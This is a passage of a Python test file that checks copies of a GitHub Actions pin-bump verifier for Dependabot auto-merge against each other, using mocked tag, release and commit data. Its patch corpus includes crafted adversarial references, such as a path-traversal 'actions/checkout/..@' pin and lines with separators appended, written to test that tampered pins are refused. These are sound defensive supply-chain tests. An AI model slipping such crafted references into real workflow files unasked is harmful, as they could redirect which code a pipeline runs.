    keep = [n for n in tree.body
            if (isinstance(n, ast.FunctionDef) and n.name in _LIFT)
            or (isinstance(n, ast.Assign) and {getattr(t, "id", "") for t in n.targets} & _LIFT)]
    assert len(keep) == 12, f"{rel}: expected 7 constants and 5 functions, found {len(keep)}"
    return keep


def _lift(rel, fn):
    ns = {"re": re, "datetime": datetime, "timedelta": timedelta, "timezone": timezone}
    exec(compile(ast.Module(body=_nodes(rel), type_ignores=[]), rel, "exec"), ns)
    return ns[fn]


def _shape(rel):
    """The lifted nodes with the only allowed differences removed: the function's
    leading underscore and type annotations."""
    out = []
    for n in _nodes(rel):
        if isinstance(n, ast.FunctionDef):
            n.name, n.returns = n.name.lstrip("_"), None
            for a in n.args.args:
                a.annotation = None
        out.append(ast.dump(n))
    return out


# Every patch in this file, so a copy that drifts on any one rule disagrees somewhere.
_CORPUS = ([p for p, _ in _REFUSED.values()] + list(_ACCEPTED.values())
           + [f"@@ -9 +9 @@\n-    uses: {_IC}@{A}\n+    uses: {_IC}@{B}{s}x\n" for s in _SEPARATORS]
           + [f["patch"] for files, _ in _EVERYTHING_ELSE for f in (files or []) if "patch" in f]
           + [f["patch"] for f in FIRST_PARTY]
           + [_patch(f"actions/checkout/..@{A} # v1.0.0", f"actions/checkout/..@{B} # v1.1.0"),
              _patch(f"actions/unlisted-action@{A} # v1.0.0", f"actions/unlisted-action@{B} # v1.1.0")])


@pytest.mark.parametrize("rel", sorted(_COPIES))
def test_every_copy_answers_every_patch_the_same(rel):
    theirs = _lift(rel, _COPIES[rel])
    assert [theirs(p) for p in _CORPUS] == [pb.patch_is_uses_only(p) for p in _CORPUS]


@pytest.mark.parametrize("rel", sorted(_COPIES))
def test_every_copy_verifies_moves_the_same(rel):
    theirs = _lift(rel, "_verify_pin_moves")
    fresh_pub = (datetime.now(timezone.utc) - timedelta(hours=12)).isoformat().replace("+00:00", "Z")
    fresh_cdate = (datetime.now(timezone.utc) - timedelta(hours=13)).isoformat().replace("+00:00", "Z")
    scenarios = [
        ({("infra-commons", "legal", A, B, None)},
         _world()),
        ({("actions", "create-github-app-token", A, B, 3)},
         _world(extra_api={
             "repos/actions/create-github-app-token/tags?per_page=100": [
                 _tag("v3.5.0", B), _tag("v3.4.0", A)],
             "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0"),
             f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(),
         })),
        ({("actions", "create-github-app-token", A, B, 3)},
         _world(extra_api={
             "repos/actions/create-github-app-token/tags?per_page=100": [
                 _tag("v3", B), _tag("v3.4.0", A)],
         })),
        ({("actions", "create-github-app-token", A, B, 3)},
         _world(extra_api={
             "repos/actions/create-github-app-token/tags?per_page=100": [_tag("v3.5.0", B)],
         })),
        ({("actions", "create-github-app-token", A, B, 3)},
         _world(extra_api={
             "repos/actions/create-github-app-token/tags?per_page=100": [
                 _tag("v3.5.0", B), _tag("v3.4.0", A)],
             "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0", published_at=fresh_pub),
             f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(date=fresh_cdate),
         })),
        ({("actions", "create-github-app-token", A, B, 3)},
         _world(extra_api={
             "repos/actions/create-github-app-token/tags?per_page=100": [
                 _tag("v3.5.0", B), _tag("v3.4.0", A)],
             "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0"),
             f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(date="2026-06-01T00:00:00Z"),
         })),
        ({("actions", "unlisted-action", A, B, 1)},
         _world()),
    ]
    assert [theirs(fetch, moves) for moves, fetch in scenarios] == [
        pb._verify_pin_moves(fetch, moves) for moves, fetch in scenarios
    ]


@pytest.mark.parametrize("rel", sorted(_COPIES))
def test_every_copy_is_the_same_code(rel):
    assert _shape(rel) == _shape("dependabot-auto-merge/pin_bump.py"), (
        f"{rel} drifted from pin_bump.py; change every copy together")
